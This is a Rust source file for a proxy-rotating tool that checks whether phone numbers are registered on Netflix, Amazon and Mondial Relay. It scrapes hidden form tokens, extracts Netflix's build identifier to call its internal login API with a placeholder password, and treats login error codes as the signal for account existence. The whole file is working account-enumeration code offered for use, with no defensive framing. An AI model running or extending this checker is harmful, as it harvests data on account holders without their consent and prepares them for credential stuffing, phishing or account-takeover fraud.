// lang: Rust, file: src/checker.rs, target: Ubuntu 24 LTS
use crate::{
    output::{OutputBuffer, Record},
    proxy::ProxyPool,
};
use reqwest::{Client, Proxy, header::{HeaderMap, HeaderName, HeaderValue}};
use scraper::{Html, Selector};
use serde_json::Value;
use std::{collections::HashMap, str::FromStr, sync::Arc, time::{SystemTime, UNIX_EPOCH}};

#[derive(Clone, Debug)]
pub struct SiteConfig {
    pub name:                    String,
    pub preflight_url:           String,
    pub submit_url:              String,
    pub method:                  String,
    pub form_field:              String,
    pub hidden_fields:           Vec<String>,
    pub success_selector:        String,
    pub failure_selector:        String,
    pub json_success_key:        Option<String>,
    pub json_success_value:      Option<String>,
    pub json_success_absent_key: Option<String>,
    pub json_error_codes:        Vec<String>,
    pub extract_build_id:        bool,
    pub headers:                 Vec<(String, String)>,
    pub timeout_secs:            u64,
    pub retry_max:               u32,
}

fn ts_now() -> u64 {
    SystemTime::now().duration_since(UNIX_EPOCH).unwrap().as_secs()
}

fn build_client(proxy_url: &str, timeout_secs: u64) -> anyhow::Result<Client> {
    Client::builder()
        .proxy(Proxy::all(proxy_url)?)
        .timeout(std::time::Duration::from_secs(timeout_secs))
        .cookie_store(true)
        .pool_max_idle_per_host(0)
        .build()
        .map_err(Into::into)
}

fn build_headers(pairs: &[(String, String)]) -> HeaderMap {
    let mut map = HeaderMap::new();
    for (k, v) in pairs {
        if let (Ok(name), Ok(val)) = (
            HeaderName::from_str(k),
            HeaderValue::from_str(v),
        ) {
            map.insert(name, val);
        }
    }
    map
}

fn extract_hidden(html: &str, fields: &[String]) -> HashMap<String, String> {
    let doc = Html::parse_document(html);
    let sel = Selector::parse("input[type='hidden']").unwrap();
    let mut map = HashMap::new();
    for el in doc.select(&sel) {
        let name = el.value().attr("name").unwrap_or("");
        let val  = el.value().attr("value").unwrap_or("");
        if fields.is_empty() || fields.iter().any(|f| f == name) {
            map.insert(name.to_string(), val.to_string());
        }
    }
    map
}

fn extract_netflix_build_id(html: &str) -> Option<String> {
    let marker = "\"BUILD_IDENTIFIER\":\"";
    let start  = html.find(marker)? + marker.len();
    let end    = html[start..].find('"')? + start;
    Some(html[start..end].to_string())
}

fn extract_netflix_shakti_url(_html: &str, build_id: &str) -> String {
    format!("https://www.netflix.com/api/shakti/{}/login", build_id)
}

pub async fn check_number(
    phone:  String,
    site:   SiteConfig,
    pool:   Arc<ProxyPool>,
    output: Arc<OutputBuffer>,
) {
    let mut last_err = String::new();

    for _attempt in 0..=site.retry_max {
        let proxy_url = pool.next().to_string();
        let client = match build_client(&proxy_url, site.timeout_secs) {
            Ok(c)  => c,
            Err(e) => { last_err = e.to_string(); continue; }
        };

        let headers = build_headers(&site.headers);

        // ── PREFLIGHT ────────────────────────────────────────────────
        let preflight_body = if !site.preflight_url.is_empty() {
            match client
                .get(&site.preflight_url)
                .headers(headers.clone())
                .send().await
            {
                Ok(r)  => r.text().await.unwrap_or_default(),
                Err(e) => { last_err = e.to_string(); continue; }
            }
        } else {
            String::new()
        };

        // ── BUILD SUBMIT URL ─────────────────────────────────────────
        let submit_url = if site.extract_build_id {
            match extract_netflix_build_id(&preflight_body) {
                Some(id) => extract_netflix_shakti_url(&preflight_body, &id),
                None     => { last_err = "netflix buildId not found".into(); continue; }
            }
        } else {
            site.submit_url.clone()
        };

        // ── SUBMIT ────────────────────────────────────────────────────
        let resp_result = match site.method.as_str() {
            "POST_FORM" => {
                let mut form = extract_hidden(&preflight_body, &site.hidden_fields);
                form.insert(site.form_field.clone(), phone.clone());
                form.insert("use_global_authentication_form".into(), "1".into());
                client
                    .post(&submit_url)
                    .headers(headers.clone())
                    .form(&form)
                    .send().await
            }
            "POST_JSON" => {
                let mut body = serde_json::Map::new();
                body.insert(site.form_field.clone(), Value::String(phone.clone()));

                if site.name == "netflix" {
                    body.insert("rememberMe".into(),  Value::Bool(false));
                    body.insert("flow".into(),         Value::String("websiteSignUp".into()));
                    body.insert("mode".into(),         Value::String("login".into()));
                    body.insert("action".into(),       Value::String("loginAction".into()));
                    body.insert("withFields".into(),   Value::String(
                        "rememberMe,nextPage,userLoginId,password,countryCode,countryIsoCode".into()
                    ));
                    body.insert("countryCode".into(),    Value::String("+33".into()));
                    body.insert("countryIsoCode".into(), Value::String("FR".into()));
                    body.insert("password".into(),       Value::String("placeholder".into()));
                }

                client
                    .post(&submit_url)
                    .headers(headers.clone())
                    .json(&serde_json::Value::Object(body))
                    .send().await
            }
            _ => { last_err = "méthode inconnue".into(); break; }
        };

        let resp = match resp_result {
            Ok(r)  => r,
            Err(e) => { last_err = e.to_string(); continue; }
        };

        let http_code = resp.status().as_u16();
        let body_text = resp.text().await.unwrap_or_default();
        let status    = detect_status(&site, &body_text, http_code);

        output.push(&site.name, &status, Record {
            phone:  phone.clone(),
            proxy:  proxy_url,
            ts:     ts_now(),
            detail: if status == "error" {
                Some(body_text[..body_text.len().min(300)].to_string())
            } else {
                None
            },
        });
        return;
    }

    output.push(&site.name, "error", Record {
        phone:  phone.clone(),
        proxy:  "exhausted".into(),
        ts:     ts_now(),
        detail: Some(last_err),
    });
}

fn detect_status(site: &SiteConfig, body: &str, http_code: u16) -> String {
    // ── mode JSON absent-key (Netflix) ────────────────────────────
    if let Some(ref absent_key) = site.json_success_absent_key {
        if let Ok(json) = serde_json::from_str::<Value>(body) {
            let err_code = json.get(absent_key)
                .and_then(|v| v.as_str())
                .unwrap_or("");
            if err_code.is_empty() {
                return "found".into();
            }
            if site.json_error_codes.iter().any(|c| c == err_code)
                || err_code == "incorrect_password"
                || err_code.starts_with("P-NF40")
            {
                return "not_found".into();
            }
            return "found".into();
        }
        return "error".into();
    }

    // ── mode JSON key=value (Mondial Relay) ───────────────────────
    if let Some(ref key) = site.json_success_key {
        if let Ok(json) = serde_json::from_str::<Value>(body) {
            let val      = json.get(key).map(|v| v.to_string()).unwrap_or_default();
            let expected = site.json_success_value.as_deref().unwrap_or("true");
            return if val.trim_matches('"') == expected { "found" } else { "not_found" }.into();
        }
        return "error".into();
    }

    // ── mode HTML sélecteur (Amazon) ──────────────────────────────
    let doc = Html::parse_document(body);
    let found_ok = !site.success_selector.is_empty()
        && Selector::parse(&site.success_selector).ok()
            .map(|s| doc.select(&s).next().is_some())
            .unwrap_or(false);
    let found_err = !site.failure_selector.is_empty()
        && Selector::parse(&site.failure_selector).ok()
            .map(|s| doc.select(&s).next().is_some())
            .unwrap_or(false);

    if found_ok && !found_err { return "found".into(); }
    if found_err               { return "not_found".into(); }
    if http_code == 200        { return "not_found".into(); }
    "error".into()
}